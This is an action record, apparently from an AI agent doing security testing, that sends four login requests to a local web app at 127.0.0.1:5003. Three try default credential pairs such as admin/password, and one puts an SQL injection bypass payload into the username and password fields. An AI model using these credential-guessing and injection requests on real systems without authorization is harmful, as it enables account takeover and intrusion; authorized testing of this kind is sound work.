# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"expectations":"admin/password 失败则返回 200 登录页含 Invalid credentials","identifier":"login_admin_password","params":{"form":{"password":"password","username":"admin"},"keyword":"Invalid credentials","method":"POST","url":"http://127.0.0.1:5003/login"},"reason":"尝试默认凭据 admin/password","tool_name":"do_http_request"},{"expectations":"admin/123456 失败则返回 200 含 Invalid credentials","identifier":"login_admin_123456","params":{"form":{"password":"123456","username":"admin"},"keyword":"Invalid credentials","method":"POST","url":"http://127.0.0.1:5003/login"},"reason":"尝试默认凭据 admin/123456","tool_name":"do_http_request"},{"expectations":"注入成功返回 302 到 /transactions 或提示变化","identifier":"login_sqli_or","params":{"form":{"password":"' OR '1'='1","username":"admin' OR '1'='1"},"method":"POST","url":"http://127.0.0.1:5003/login"},"reason":"测试登录表单 SQL 注入绕过","tool_name":"do_http_request"},{"expectations":"302 且 Set-Cookie 变化说明登录成功","identifier":"login_user_user","params":{"form":{"password":"user","username":"user"},"method":"POST","url":"http://127.0.0.1:5003/login"},"reason":"尝试默认凭据 user/user","tool_name":"do_http_request"}],"identifier":"credential_and_sqli_tests"}
```

